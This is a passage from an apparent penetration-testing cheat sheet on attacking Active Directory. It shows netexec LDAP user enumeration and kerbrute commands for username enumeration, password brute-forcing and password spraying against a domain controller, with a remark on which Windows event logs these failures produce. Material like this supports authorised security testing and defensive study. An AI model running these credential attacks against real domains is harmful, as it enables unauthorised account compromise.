```powershell
$ netexec ldap 10.0.2.11 -u 'username' -p 'password' --kdcHost 10.0.2.11 --users
LDAP        10.0.2.11       389    dc01       Guest      badpwdcount: 0 pwdLastSet: <never>
LDAP        10.0.2.11       389    dc01       krbtgt     badpwdcount: 0 pwdLastSet: <never>
```

## Kerberos pre-auth bruteforcing

Using [ropnop/kerbrute](https://github.com/ropnop/kerbrute), a tool to perform Kerberos pre-auth bruteforcing.

> Kerberos pre-authentication errors are not logged in Active Directory with a normal **Logon failure event (4625)**, but rather with specific logs to **Kerberos pre-authentication failure (4771)**.

- Username bruteforce

  ```powershell
  ./kerbrute_linux_amd64 userenum -d domain.local --dc 10.10.10.10 usernames.txt
  ```

- Password bruteforce

  ```powershell
  ./kerbrute_linux_amd64 bruteuser -d domain.local --dc 10.10.10.10 rockyou.txt username
  ```

- Password spray

  ```powershell
  ./kerbrute_linux_amd64 passwordspray -d domain.local --dc 10.10.10.10 domain_users.txt Password123
  ./kerbrute_linux_amd64 passwordspray -d domain.local --dc 10.10.10.10 domain_users.txt rockyou.txt
  ./kerbrute_linux_amd64 passwordspray -d domain.local --dc 10.10.10.10 domain_users.txt '123456' -v --delay 100 -o kerbrute-passwordspray-123456.log
  ```

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
